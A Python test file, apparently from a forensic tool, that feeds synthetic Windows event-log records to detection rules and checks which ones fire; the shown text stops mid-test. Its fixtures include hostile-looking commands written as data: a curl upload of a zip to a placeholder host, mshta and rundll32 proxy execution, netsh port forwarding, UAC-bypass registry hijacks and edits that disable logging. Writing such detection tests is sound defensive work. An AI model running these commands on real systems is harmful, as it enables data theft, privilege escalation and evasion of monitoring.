"""Tests for EVTX event-log detection rules using synthetic, made-up records."""
from __future__ import annotations

import json
import shutil
import subprocess
import unittest
from pathlib import Path

from backend.listings import _finding_key

ROOT = Path(__file__).resolve().parent.parent


def run_evtx_worker(log_name: str, channel: str, events: list[dict], include_calm: bool = False) -> list[dict]:
    """Build a synthetic .evtx file in memory, load it in docs/worker.js, and return non-log findings."""
    script = r'''
const fs = require("fs"), path = require("path");
const root = process.argv[1], logName = process.argv[2], channel = process.argv[3], evList = JSON.parse(fs.readFileSync(0, "utf8")), incCalm = process.argv[4] === "1";
global.window = {}; global.self = global;
for (const n of ["patterns.js", "worker.js", "unpack.js", "hashes.js", "fieldnotes.js"]) try { require(path.join(root, "docs", n)); } catch {}
require(path.join(root, "docs/evidence/evtx.js"));
require(path.join(root, "docs/evidence/evtx.make.js"));
const fresh = (f) => new Function("return (" + f + ")()")();
global.TRAWL_READ = { evtx: fresh(window.TRAWL_READERS.evtx) };
const make = window.TRAWL_MAKERS.evtx();
const bytes = make.log({ channel, computer: "FS01.example.test", events: evList });
const R = window.JEB_RULES, on = new Set(R.defaultRegions), keep = (x) => !x.region || on.has(x.region);
const rules = { ...R, patterns: R.patterns.filter(keep), detectors: R.detectors.filter(keep), folderDetectors: R.folderDetectors.filter(keep) };
const files = [{ file: new File([bytes], logName), path: "C/Windows/System32/winevt/Logs/" + logName }];
let id = 0, loaded;
const w = new Map();
const ask = (type, a) => new Promise((ok, no) => { w.set(++id, [ok, no]); global.onmessage({ data: { ...a, type, id } }); });
global.postMessage = (d) => {
  if (d.type === "error") throw Error(d.message);
  if (d.type === "done") loaded(d);
  if (d.id && w.has(d.id)) { const [ok, no] = w.get(d.id); w.delete(d.id); d.error ? no(Error(d.error)) : ok(d.result); }
};
(async () => {
  await new Promise((ok) => { loaded = ok; window.JEB_WORKER(); global.onmessage({ data: { type: "load", files, rules, includeDeleted: false } }); });
  const got = await ask("findings", {});
  const ruleMap = new Map(got.catalogue.rules.map((r) => [r.id, r]));
  const out = got.findings.filter((f) => (incCalm || !f.calm) && (f.event || !/\.evtx$/i.test(f.name || "")))
    .map((f) => ({ rule: f.rule, weight: ruleMap.get(f.rule).weight, calm: !!f.calm, key: f.key, what: f.event ? f.event.what : "", detail: f.event ? f.event.detail : "", command: f.event ? f.event.command : "" }));
  process.stdout.write(JSON.stringify(out), () => process.exit(0));
})().catch((e) => { console.error(e); process.exit(1); });
'''
    res = subprocess.run(["node", "-e", script, str(ROOT), log_name, channel, "1" if include_calm else "0"], input=json.dumps(events), capture_output=True, text=True, encoding="utf-8", timeout=60)
    if res.returncode != 0:
        raise RuntimeError(res.stderr)
    return json.loads(res.stdout)


@unittest.skipUnless(shutil.which("node"), "Node is not installed")
class EvtxRuleTests(unittest.TestCase):
    T = 1773133200  # 2026-03-10 09:00:00 UTC

    def test_application_log_remote_msi_lsass_exit_and_sql_blocked(self):
        events = [
            # Telling: HTTP MSI package (1040 + 1042 group into one finding)
            {"channel": "Application", "provider": "MsiInstaller", "id": 1040, "t": self.T, "data": ["https://files.example.test/pkg.msi", "1001"]},
            {"channel": "Application", "provider": "MsiInstaller", "id": 1042, "t": self.T + 5, "data": ["https://files.example.test/pkg.msi", "1001"]},
            # Ordinary lookalike: local MSI package
            {"channel": "Application", "provider": "MsiInstaller", "id": 1040, "t": self.T + 10, "data": ["C:\\Users\\sam\\Downloads\\clock.msi", "1002"]},
            # Telling: ProcessExitMonitor watching lsass.exe
            {"channel": "Application", "provider": "Microsoft-Windows-ProcessExitMonitor", "id": 3001, "t": self.T + 20, "data": {"param1": "C:\\Windows\\System32\\lsass.exe", "param2": "C:\\Users\\sam\\Desktop\\watcher.exe"}},
            # Ordinary lookalike: ProcessExitMonitor watching an ordinary app
            {"channel": "Application", "provider": "Microsoft-Windows-ProcessExitMonitor", "id": 3001, "t": self.T + 25, "data": {"param1": "C:\\Program Files\\Example\\app.exe", "param2": "C:\\Tools\\dbg.exe"}},
            # Telling: MSSQL 15281 for xp_cmdshell
            {"channel": "Application", "provider": "MSSQLSERVER", "id": 15281, "t": self.T + 30, "data": ["procedure", "sys.xp_cmdshell", "xp_cmdshell"]},
            # Ordinary lookalike: MSSQL 15281 for another component
            {"channel": "Application", "provider": "MSSQLSERVER", "id": 15281, "t": self.T + 35, "data": ["procedure", "sys.sp_OACreate", "Ole Automation Procedures"]},
        ]
        got = run_evtx_worker("Application.evtx", "Application", events)
        by_rule = {f["rule"]: f for f in got}
        self.assertEqual(sorted(by_rule), ["ev-lsass-exit", "ev-msi-url", "ev-sql-blocked"])
        self.assertEqual(len(got), 3)
        self.assertIn("files.example.test/pkg.msi", by_rule["ev-msi-url"]["detail"])
        self.assertIn("lsass.exe", by_rule["ev-lsass-exit"]["detail"])
        self.assertIn("xp_cmdshell", by_rule["ev-sql-blocked"]["detail"])

    def test_security_log_dsrm_sid_history_boot_and_anon_computer_pw(self):
        events = [
            # Telling: 4794 DSRM password change attempt
            {"id": 4794, "t": self.T, "provider": "Microsoft-Windows-Security-Auditing", "data": {"SubjectUserName": "admin", "SubjectDomainName": "EXAMPLE", "Status": "0x0"}},
            # Telling: 4765 SID history added
            {"id": 4765, "t": self.T + 10, "provider": "Microsoft-Windows-Security-Auditing", "data": {"SubjectUserName": "admin", "SubjectDomainName": "EXAMPLE", "TargetUserName": "j.example", "TargetDomainName": "EXAMPLE", "TargetSid": "S-1-5-21-1-2-3-1105", "SidList": "S-1-5-21-1-2-3-512"}},
            # Telling: 4826 with test signing on
            {"id": 4826, "t": self.T + 20, "provider": "Microsoft-Windows-Security-Auditing", "data": {"SubjectUserSid": "S-1-5-18", "LoadOptions": "-", "TestSigning": "%%1842", "KernelDebug": "%%1843", "DisableIntegrityChecks": "%%1843"}},
            # Ordinary lookalike: 4826 normal boot (all off)
            {"id": 4826, "t": self.T + 25, "provider": "Microsoft-Windows-Security-Auditing", "data": {"SubjectUserSid": "S-1-5-18", "LoadOptions": "-", "TestSigning": "%%1843", "KernelDebug": "%%1843", "DisableIntegrityChecks": "%%1843"}},
            # Telling: 4742 ANONYMOUS LOGON changed computer password
            {"id": 4742, "t": self.T + 30, "provider": "Microsoft-Windows-Security-Auditing", "data": {"SubjectUserSid": "S-1-5-7", "SubjectUserName": "ANONYMOUS LOGON", "SubjectDomainName": "NT AUTHORITY", "TargetUserName": "DC01$", "TargetDomainName": "EXAMPLE", "TargetSid": "S-1-5-21-1-2-3-1000", "PasswordLastSet": "3/10/2026 9:00:30 AM"}},
            # Ordinary lookalike 1: 4742 normal computer account password rotation by machine itself
            {"id": 4742, "t": self.T + 35, "provider": "Microsoft-Windows-Security-Auditing", "data": {"SubjectUserSid": "S-1-5-18", "SubjectUserName": "DC01$", "SubjectDomainName": "EXAMPLE", "TargetUserName": "DC01$", "TargetDomainName": "EXAMPLE", "TargetSid": "S-1-5-21-1-2-3-1000", "PasswordLastSet": "3/10/2026 9:00:35 AM"}},
            # Ordinary lookalike 2: 4742 ANONYMOUS LOGON with no password change
            {"id": 4742, "t": self.T + 40, "provider": "Microsoft-Windows-Security-Auditing", "data": {"SubjectUserSid": "S-1-5-7", "SubjectUserName": "ANONYMOUS LOGON", "SubjectDomainName": "NT AUTHORITY", "TargetUserName": "DC01$", "TargetDomainName": "EXAMPLE", "TargetSid": "S-1-5-21-1-2-3-1000", "PasswordLastSet": "-"}},
        ]
        got = run_evtx_worker("Security.evtx", "Security", events)
        by_rule = {f["rule"]: f for f in got}
        self.assertEqual(sorted(by_rule), ["ev-anon-computer-password", "ev-boot-options", "ev-dsrm-password", "ev-sid-history"])
        self.assertEqual(len(got), 4)
        self.assertIn("test signing", by_rule["ev-boot-options"]["detail"].lower())
        self.assertEqual(by_rule["ev-boot-options"]["weight"], 2)
        self.assertIn("DC01$", by_rule["ev-anon-computer-password"]["detail"])

    def test_anon_computer_password_calm_only_during_domain_setup(self):
        krbtgt = {"id": 4720, "t": self.T, "provider": "Microsoft-Windows-Security-Auditing",
            "data": {"SubjectUserSid": "S-1-5-7", "SubjectUserName": "ANONYMOUS LOGON", "SubjectDomainName": "NT AUTHORITY",
                     "TargetUserName": "krbtgt", "TargetDomainName": "EXAMPLE", "TargetSid": "S-1-5-21-1-2-3-502"}}
        pw = lambda dt: {"id": 4742, "t": self.T + dt, "provider": "Microsoft-Windows-Security-Auditing",
            "data": {"SubjectUserSid": "S-1-5-7", "SubjectUserName": "ANONYMOUS LOGON", "SubjectDomainName": "NT AUTHORITY",
                     "TargetUserName": "DC01$", "TargetDomainName": "EXAMPLE", "TargetSid": "S-1-5-21-1-2-3-1000", "PasswordLastSet": "3/10/2026 9:00:30 AM"}}
        # 1. Domain setup alone (within 10 minutes of krbtgt) is ordinary
        setup_only = [f for f in run_evtx_worker("Security.evtx", "Security", [krbtgt, pw(30)], include_calm=True) if f["rule"] == "ev-anon-computer-password"]
        self.assertEqual(len(setup_only), 1)
        self.assertTrue(setup_only[0]["calm"])
        # 2. Same computer account changed again 200 days later stays a standing finding
        later = [f for f in run_evtx_worker("Security.evtx", "Security", [krbtgt, pw(30), pw(200 * 86400)], include_calm=True) if f["rule"] == "ev-anon-computer-password"]
        self.assertEqual(len(later), 1)
        self.assertFalse(later[0]["calm"])
        # 3. Anonymous change with no krbtgt creation stays a standing finding
        no_krbtgt = [f for f in run_evtx_worker("Security.evtx", "Security", [pw(30)], include_calm=True) if f["rule"] == "ev-anon-computer-password"]
        self.assertEqual(len(no_krbtgt), 1)
        self.assertFalse(no_krbtgt[0]["calm"])

    def test_ev_proxy_additions_and_lookalikes(self):
        proc = lambda dt, img, cmd: {"id": 4688, "t": self.T + dt, "provider": "Microsoft-Windows-Security-Auditing",
            "data": {"SubjectUserName": "sam", "SubjectDomainName": "EXAMPLE", "NewProcessName": img, "CommandLine": cmd, "ParentProcessName": "C:\\Windows\\System32\\cmd.exe"}}
        events = [
            # Telling: mshta .hta in user folder
            proc(0, "C:\\Windows\\System32\\mshta.exe", '"C:\\Windows\\System32\\mshta.exe" "C:\\Users\\Public\\notice.hta"'),
            # Lookalike: mshta .hta in Program Files
            proc(5, "C:\\Windows\\System32\\mshta.exe", '"C:\\Windows\\System32\\mshta.exe" "C:\\Program Files\\Example\\guide.hta"'),
            # Telling: rundll32 shdocvw.dll,OpenURL
            proc(10, "C:\\Windows\\System32\\rundll32.exe", '"C:\\Windows\\System32\\rundll32.exe" shdocvw.dll,OpenURL C:\\Temp\\link.url'),
            # Telling: rundll32 Control_RunDLL on .cpl outside System32/SysWOW64
            proc(15, "C:\\Windows\\System32\\rundll32.exe", '"C:\\Windows\\System32\\rundll32.exe" Shell32.dll,Control_RunDLL "C:\\Users\\sam\\Downloads\\panel.cpl"'),
            # Lookalike: rundll32 Control_RunDLL on System32 .cpl
            proc(20, "C:\\Windows\\System32\\rundll32.exe", '"C:\\Windows\\System32\\rundll32.exe" Shell32.dll,Control_RunDLL "C:\\Windows\\System32\\desk.cpl"'),
            # Telling: explorer /root starting an .exe
            proc(25, "C:\\Windows\\explorer.exe", 'explorer.exe /root,"C:\\Windows\\System32\\notepad.exe"'),
            # Lookalike: explorer /root opening a folder
            proc(30, "C:\\Windows\\explorer.exe", 'explorer.exe /root,"C:\\Users\\sam\\Documents"'),
            # Telling: msxsl with a user folder
            proc(35, "C:\\Tools\\msxsl.exe", 'msxsl.exe C:\\Users\\sam\\AppData\\Local\\in.xml C:\\Users\\sam\\AppData\\Local\\run.xsl'),
            # Lookalike: msxsl in Program Files
            proc(40, "C:\\Tools\\msxsl.exe", 'msxsl.exe "C:\\Program Files\\Example\\in.xml" "C:\\Program Files\\Example\\style.xsl"'),
            # Telling: shortened netsh portproxy add
            proc(45, "C:\\Windows\\System32\\netsh.exe", 'netsh i p a v l=8443 listena=10.0.0.5 connectp=3389 connecta=10.0.0.9'),
            # Lookalike: ordinary netsh portproxy show
            proc(50, "C:\\Windows\\System32\\netsh.exe", 'netsh interface portproxy show all'),
        ]
        got = [f for f in run_evtx_worker("Security.evtx", "Security", events) if f["rule"] == "ev-proxy"]
        cmds = [f["command"] for f in got]
        self.assertEqual(len(got), 6, cmds)
        self.assertTrue(any("Public\\notice.hta" in c for c in cmds))
        self.assertTrue(any("shdocvw.dll,OpenURL" in c for c in cmds))
        self.assertTrue(any("Downloads\\panel.cpl" in c for c in cmds))
        self.assertTrue(any("/root," in c and "notepad.exe" in c for c in cmds))
        self.assertTrue(any("msxsl.exe C:\\Users\\sam" in c for c in cmds))
        self.assertTrue(any("netsh i p a v" in c for c in cmds))
        self.assertFalse(any("guide.hta" in c or "desk.cpl" in c or "Documents" in c or "style.xsl" in c or "show all" in c for c in cmds))

    def test_ev_sent_command_keeps_key_when_more_proxies_also_matches(self):
        from backend.listings import _finding_key
        cmd = "curl.exe -T C:\\Users\\sam\\a.zip https://files.example.test/up & mshta C:\\Users\\a\\x.hta"
        events = [{
            "id": 4688, "t": self.T, "provider": "Microsoft-Windows-Security-Auditing",
            "data": {"SubjectUserName": "sam", "SubjectDomainName": "EXAMPLE", "NewProcessName": "C:\\Windows\\System32\\cmd.exe", "CommandLine": cmd, "ParentProcessName": "C:\\Windows\\System32\\cmd.exe"},
        }]
        got = run_evtx_worker("Security.evtx", "Security", events)
        rules = [f["rule"] for f in got]
        self.assertEqual(rules, ["ev-sent-command"], got)
        self.assertEqual(got[0]["key"], _finding_key("ev-sent-command", cmd[:160]))

    def test_control_rundll_leaves_out_program_files_cpl(self):
        proc = lambda dt, cmd: {"id": 4688, "t": self.T + dt, "provider": "Microsoft-Windows-Security-Auditing",
            "data": {"SubjectUserName": "sam", "SubjectDomainName": "EXAMPLE", "NewProcessName": "C:\\Windows\\System32\\rundll32.exe", "CommandLine": cmd, "ParentProcessName": "C:\\Windows\\explorer.exe"}}
        events = [
            # Ordinary: Java Control Panel in Program Files and Program Files (x86)
            proc(0, '"C:\\Windows\\System32\\rundll32.exe" Shell32.dll,Control_RunDLL "C:\\Program Files\\Java\\jre\\bin\\javacpl.cpl"'),
            proc(5, '"C:\\Windows\\System32\\rundll32.exe" Shell32.dll,Control_RunDLL "C:\\Program Files (x86)\\Java\\jre\\bin\\javacpl.cpl"'),
            # Telling: same filename in a user's Downloads folder
            proc(10, '"C:\\Windows\\System32\\rundll32.exe" Shell32.dll,Control_RunDLL "C:\\Users\\sam\\Downloads\\javacpl.cpl"'),
        ]
        got = [f for f in run_evtx_worker("Security.evtx", "Security", events) if f["rule"] == "ev-proxy"]
        self.assertEqual(len(got), 1, got)
        self.assertIn("Downloads\\javacpl.cpl", got[0]["command"])

    def test_odd_parent_shell_rule_and_lookalikes(self):
        sys1 = lambda dt, img, cmd, par, pcmd="": {"id": 1, "t": self.T + dt, "provider": "Microsoft-Windows-Sysmon",
            "data": {"User": "EXAMPLE\\sam", "Image": img, "CommandLine": cmd, "ParentImage": par, "ParentCommandLine": pcmd or par}}
        events = [
            # Telling: winlogon, wuauclt, ftp, WmiPrvSE->ADMIN$, mmc -Embedding
            sys1(0, "C:\\Windows\\System32\\cmd.exe", "cmd.exe", "C:\\Windows\\System32\\winlogon.exe"),
            sys1(5, "C:\\Windows\\System32\\cmd.exe", "cmd.exe /c dir", "C:\\Windows\\System32\\wuauclt.exe"),
            sys1(10, "C:\\Windows\\System32\\cmd.exe", "cmd.exe /c hostname", "C:\\Windows\\System32\\ftp.exe"),
            sys1(15, "C:\\Windows\\System32\\cmd.exe", "cmd.exe /Q /c whoami 1> \\\\127.0.0.1\\ADMIN$\\__out 2>&1", "C:\\Windows\\System32\\wbem\\WmiPrvSE.exe"),
            sys1(20, "C:\\Windows\\System32\\cmd.exe", "cmd.exe /c ipconfig", "C:\\Windows\\System32\\mmc.exe", "C:\\Windows\\System32\\mmc.exe -Embedding"),
            # Lookalikes that must NOT fire
            sys1(25, "C:\\Windows\\System32\\cmd.exe", "cmd.exe /c echo ok", "C:\\Windows\\System32\\wbem\\WmiPrvSE.exe"),
            sys1(30, "C:\\Windows\\System32\\cmd.exe", "cmd.exe /c dir", "C:\\Windows\\System32\\mmc.exe", "C:\\Windows\\System32\\mmc.exe services.msc"),
            sys1(35, "C:\\Windows\\System32\\cmd.exe", "cmd.exe /c dir", "C:\\Windows\\System32\\svchost.exe"),
            sys1(40, "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "powershell.exe -NoProfile", "C:\\Windows\\System32\\wsmprovhost.exe"),
            sys1(45, "C:\\Windows\\System32\\cmd.exe", "cmd.exe /c ipconfig", "C:\\Windows\\System32\\winrshost.exe"),
            sys1(50, "C:\\Windows\\System32\\cmd.exe", "cmd.exe", "C:\\Windows\\explorer.exe"),
        ]
        got = [f for f in run_evtx_worker("Microsoft-Windows-Sysmon%4Operational.evtx", "Microsoft-Windows-Sysmon/Operational", events) if f["rule"] == "ev-odd-parent"]
        self.assertEqual(len(got), 5, got)
        details = [f["detail"] for f in got]
        self.assertTrue(any("winlogon.exe" in d for d in details))
        self.assertTrue(any("wuauclt.exe" in d for d in details))
        self.assertTrue(any("ftp.exe" in d for d in details))
        self.assertTrue(any("WmiPrvSE.exe" in d for d in details))
        self.assertTrue(any("mmc.exe -Embedding" in d for d in details))

    def test_ev_powershell_joined_call_and_lookalikes(self):
        ps4104 = lambda dt, text: {"id": 4104, "t": self.T + dt, "provider": "Microsoft-Windows-PowerShell",
            "data": {"MessageNumber": 1, "MessageTotal": 1, "ScriptBlockText": text, "ScriptBlockId": f"id-{dt}"}}
        events = [
            # Telling: & running a name joined from quoted pieces
            ps4104(0, "$d='tmp'; &('ne'+'w-'+'item') $env:TEMP\\work -ItemType Directory"),
            # Telling: . running a name joined from double-quoted pieces
            ps4104(5, '.("in" + "voke-item") $env:TEMP\\work\\run.exe'),
            # Lookalike 1: ordinary string concatenation without & or . call
            ps4104(10, "$p = 'C:\\Users\\sam\\' + 'report.txt'; Get-Item $p"),
            # Lookalike 2: method call on an object with concatenated string args
            ps4104(15, "$helper.Open('part1' + 'part2')"),
            # Lookalike 3: & calling a single quoted path
            ps4104(20, "& 'C:\\Program Files\\Example\\tool.exe' --version"),
        ]
        got = [f for f in run_evtx_worker("Microsoft-Windows-PowerShell%4Operational.evtx", "Microsoft-Windows-PowerShell/Operational", events) if f["rule"] == "ev-powershell"]
        self.assertEqual(len(got), 2, got)
        cmds = [f["command"] for f in got]
        self.assertTrue(any("&('ne'+'w-'+'item')" in c for c in cmds))
        self.assertTrue(any('.("in" + "voke-item")' in c for c in cmds))

    def test_ev_injected_script_and_iis_sources_and_lookalike(self):
        sys8 = lambda dt, src, tgt: {"id": 8, "t": self.T + dt, "provider": "Microsoft-Windows-Sysmon",
            "data": {"SourceUser": "EXAMPLE\\sam", "SourceImage": src, "TargetImage": tgt}}
        events = [
            # Telling: powershell.exe injecting into notepad.exe
            sys8(0, "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "C:\\Windows\\System32\\notepad.exe"),
            # Telling: w3wp.exe injecting into notepad.exe
            sys8(5, "C:\\Windows\\System32\\inetsrv\\w3wp.exe", "C:\\Windows\\System32\\notepad.exe"),
            # Lookalike: ordinary Program Files debugger injecting into notepad.exe
            sys8(10, "C:\\Program Files\\Example Debugger\\dbg.exe", "C:\\Windows\\System32\\notepad.exe"),
        ]
        got = [f for f in run_evtx_worker("Microsoft-Windows-Sysmon%4Operational.evtx", "Microsoft-Windows-Sysmon/Operational", events) if f["rule"] == "ev-injected"]
        self.assertEqual(len(got), 2, got)
        keys = [f["key"] for f in got]
        self.assertEqual(len(set(keys)), 2)

    def test_sysmon_uac_bypass_registry_and_lookalikes(self):
        reg13 = lambda dt, img, target, val: {"id": 13, "t": self.T + dt, "provider": "Microsoft-Windows-Sysmon",
            "data": {"EventType": "SetValue", "User": "EXAMPLE\\sam", "Image": img, "TargetObject": target, "Details": val}}
        events = [
            # Telling: ms-settings hijack, windir hijack, App Paths control.exe
            reg13(0, "C:\\Windows\\System32\\reg.exe", "HKU\\S-1-5-21-1-2-3-1000_Classes\\ms-settings\\shell\\open\\command\\(Default)", "C:\\Windows\\System32\\cmd.exe"),
            reg13(5, "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "HKU\\S-1-5-21-1-2-3-1000\\Environment\\windir", "C:\\Users\\sam\\AppData\\Local\\Temp\\x"),
            reg13(10, "C:\\Windows\\System32\\reg.exe", "HKU\\S-1-5-21-1-2-3-1000\\Software\\Microsoft\\Windows\\CurrentVersion\\App Paths\\control.exe\\(Default)", "C:\\Windows\\System32\\cmd.exe"),
            # Lookalikes: custom extension, Environment PATH, HKLM App Paths
            reg13(15, "C:\\Program Files\\Example\\setup.exe", "HKU\\S-1-5-21-1-2-3-1000_Classes\\examplefile\\shell\\open\\command\\(Default)", "\"C:\\Program Files\\Example\\app.exe\" \"%1\""),
            reg13(20, "C:\\Program Files\\Example\\setup.exe", "HKU\\S-1-5-21-1-2-3-1000\\Environment\\PATH", "C:\\Program Files\\Example\\bin"),
            reg13(25, "C:\\Windows\\System32\\msiexec.exe", "HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\App Paths\\control.exe\\(Default)", "C:\\Windows\\System32\\control.exe"),
        ]
        got = [f for f in run_evtx_worker("Microsoft-Windows-Sysmon%4Operational.evtx", "Microsoft-Windows-Sysmon/Operational", events) if f["rule"] == "ev-sysmon-uac"]
        self.assertEqual(len(got), 3, got)

    def test_sysmon_uac_delegate_execute_only_when_empty(self):
        reg13 = lambda dt, img, target, val: {"id": 13, "t": self.T + dt, "provider": "Microsoft-Windows-Sysmon",
            "data": {"EventType": "SetValue", "User": "EXAMPLE\\sam", "Image": img, "TargetObject": target, "Details": val}}
        events = [
            # Ordinary: Windows registering a COM class ID in DelegateExecute
            reg13(0, "C:\\Windows\\System32\\svchost.exe", "HKU\\S-1-5-21-1-2-3-1000_Classes\\Folder\\shell\\open\\command\\DelegateExecute", "{4ED3A719-CEA8-4BD9-910D-E252F997AFC2}"),
            # Hostile: empty DelegateExecute (empty string and Sysmon's "(Empty)")
            reg13(5, "C:\\Windows\\System32\\reg.exe", "HKU\\S-1-5-21-1-2-3-1000_Classes\\ms-settings\\shell\\open\\command\\DelegateExecute", ""),
            reg13(10, "C:\\Windows\\System32\\reg.exe", "HKU\\S-1-5-21-1-2-3-1000_Classes\\Folder\\shell\\open\\command\\DelegateExecute", "(Empty)"),
        ]
        got = [f for f in run_evtx_worker("Microsoft-Windows-Sysmon%4Operational.evtx", "Microsoft-Windows-Sysmon/Operational", events) if f["rule"] == "ev-sysmon-uac"]
        self.assertEqual(len(got), 2, got)
        self.assertFalse(any("4ED3A719" in f["detail"] for f in got))

    def test_sysmon_uac_folder_handler_self_registration_and_lookalikes(self):
        reg13 = lambda dt, img, target, val: {"id": 13, "t": self.T + dt, "provider": "Microsoft-Windows-Sysmon",
            "data": {"EventType": "SetValue", "User": "EXAMPLE\\sam", "Image": img, "TargetObject": target, "Details": val}}
        key = "HKU\\S-1-5-21-1-2-3-1000_Classes\\Folder\\shell\\open\\command\\(Default)"
        events = [
            # Ordinary: Program Files app registering itself as a Folder handler
            reg13(0, "C:\\Program Files\\Example Editor\\editor.exe", key, '"C:\\Program Files\\Example Editor\\editor.exe" "%1"'),
            # Hostile 1: Program Files app pointing Folder handler at a different program
            reg13(5, "C:\\Program Files\\Example Editor\\editor.exe", key, "C:\\Windows\\System32\\cmd.exe /c whoami"),
            # Hostile 2: user-folder program registering itself as a Folder handler
            reg13(10, "C:\\Users\\sam\\AppData\\Local\\Temp\\editor.exe", key, '"C:\\Users\\sam\\AppData\\Local\\Temp\\editor.exe" "%1"'),
        ]
        got = [f for f in run_evtx_worker("Microsoft-Windows-Sysmon%4Operational.evtx", "Microsoft-Windows-Sysmon/Operational", events) if f["rule"] == "ev-sysmon-uac"]
        self.assertEqual(len(got), 2, got)
        cmds = [f["command"] for f in got]
        self.assertTrue(any("cmd.exe" in c for c in cmds))
        self.assertTrue(any("Temp\\editor.exe" in c for c in cmds))

    def test_sysmon_defense_off_registry_and_lookalikes(self):
        reg = lambda eid, dt, etype, img, target, val="": {"id": eid, "t": self.T + dt, "provider": "Microsoft-Windows-Sysmon",
            "data": {"EventType": etype, "User": "EXAMPLE\\sam", "Image": img, "TargetObject": target, "Details": val}}
        events = [
            # Telling: EnableLUA=0, EnableScriptBlockLogging=0, __PSLockdownPolicy deleted
            reg(13, 0, "SetValue", "C:\\Windows\\System32\\reg.exe", "HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System\\EnableLUA", "DWORD (0x00000000)"),
            reg(13, 5, "SetValue", "C:\\Windows\\System32\\reg.exe", "HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows\\PowerShell\\ScriptBlockLogging\\EnableScriptBlockLogging", "DWORD (0x00000000)"),
            reg(12, 10, "DeleteValue", "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "HKLM\\SYSTEM\\CurrentControlSet\\Control\\Session Manager\\Environment\\__PSLockdownPolicy"),
            # Lookalikes: turning protections ON (1) or creating key
            reg(13, 15, "SetValue", "C:\\Windows\\System32\\svchost.exe", "HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System\\EnableLUA", "DWORD (0x00000001)"),
            reg(13, 20, "SetValue", "C:\\Windows\\System32\\svchost.exe", "HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows\\PowerShell\\ScriptBlockLogging\\EnableScriptBlockLogging", "DWORD (0x00000001)"),
            reg(12, 25, "CreateKey", "C:\\Windows\\System32\\svchost.exe", "HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows\\PowerShell\\ScriptBlockLogging\\EnableScriptBlockLogging"),
        ]
        got = [f for f in run_evtx_worker("Microsoft-Windows-Sysmon%4Operational.evtx", "Microsoft-Windows-Sysmon/Operational", events) if f["rule"] == "ev-sysmon-defense-off"]
        self.assertEqual(len(got), 3, got)

    def test_sysmon_scriptblock_delete_by_svchost_only_ordinary(self):
        reg = lambda eid, dt, etype, img, val="": {"id": eid, "t": self.T + dt, "provider": "Microsoft-Windows-Sysmon",
            "data": {"EventType": etype, "User": "NT AUTHORITY\\SYSTEM", "Image": img,
                     "TargetObject": "HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows\\PowerShell\\ScriptBlockLogging\\EnableScriptBlockLogging", "Details": val}}
        events = [
            # Ordinary: policy refresh by System32\svchost.exe deleting the value
            reg(12, 0, "DeleteValue", "C:\\Windows\\System32\\svchost.exe"),
            # Hostile 1: System32\svchost.exe setting it to 0
            reg(13, 5, "SetValue", "C:\\Windows\\System32\\svchost.exe", "DWORD (0x00000000)"),
            # Hostile 2: lookalike svchost.exe in Temp deleting it
            reg(12, 10, "DeleteValue", "C:\\Users\\sam\\AppData\\Local\\Temp\\svchost.exe"),
            # Hostile 3: reg.exe deleting it
            reg(12, 15, "DeleteValue", "C:\\Windows\\System32\\reg.exe"),
        ]
        got = [f for f in run_evtx_worker("Microsoft-Windows-Sysmon%4Operational.evtx", "Microsoft-Windows-Sysmon/Operational", events) if f["rule"] == "ev-sysmon-defense-off"]
        self.assertEqual(len(got), 3, got)

    def test_sysmon_reg_persist_and_lookalikes(self):
        reg13 = lambda dt, img, target, val: {"id": 13, "t": self.T + dt, "provider": "Microsoft-Windows-Sysmon",
            "data": {"EventType": "SetValue", "User": "EXAMPLE\\sam", "Image": img, "TargetObject": target, "Details": val}}
        events = [
            # Telling: Winlogon Shell hijack, Startup redirect, unnamed Run value, SAM F edit by non-lsass
            reg13(0, "C:\\Users\\sam\\AppData\\Local\\Temp\\drop.exe", "HKU\\S-1-5-21-1-2-3-1000\\Software\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon\\Shell", "explorer.exe, C:\\Users\\sam\\AppData\\Roaming\\stay.exe"),
            reg13(5, "C:\\Windows\\System32\\reg.exe", "HKU\\S-1-5-21-1-2-3-1000\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\User Shell Folders\\Startup", "C:\\Users\\Public\\start"),
            reg13(10, "C:\\Users\\sam\\AppData\\Local\\Temp\\drop.exe", "HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run\\", "C:\\Users\\Public\\stay.exe"),
            reg13(15, "C:\\Windows\\Microsoft.NET\\Framework64\\v4.0.30319\\MSBuild.exe", "HKLM\\SAM\\SAM\\Domains\\Account\\Users\\000001F5\\F", "Binary Data"),
            # Lookalikes: default Winlogon Shell, named Run entry, lsass editing SAM F
            reg13(20, "C:\\Windows\\System32\\winlogon.exe", "HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon\\Shell", "explorer.exe"),
            reg13(25, "C:\\Program Files\\Example\\setup.exe", "HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run\\ExampleApp", "\"C:\\Program Files\\Example\\app.exe\""),
            reg13(30, "C:\\Windows\\System32\\lsass.exe", "HKLM\\SAM\\SAM\\Domains\\Account\\Users\\000001F5\\F", "Binary Data"),
        ]
        got = [f for f in run_evtx_worker("Microsoft-Windows-Sysmon%4Operational.evtx", "Microsoft-Windows-Sysmon/Operational", events) if f["rule"] == "ev-sysmon-reg-persist"]
        self.assertEqual(len(got), 4, got)

    def test_sysmon_startup_folder_default_paths_and_lookalikes(self):
        reg13 = lambda dt, target, val: {"id": 13, "t": self.T + dt, "provider": "Microsoft-Windows-Sysmon",
            "data": {"EventType": "SetValue", "User": "EXAMPLE\\sam", "Image": "C:\\Windows\\System32\\svchost.exe", "TargetObject": target, "Details": val}}
        u_key = "HKU\\S-1-5-21-1-2-3-1000\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\User Shell Folders\\Startup"
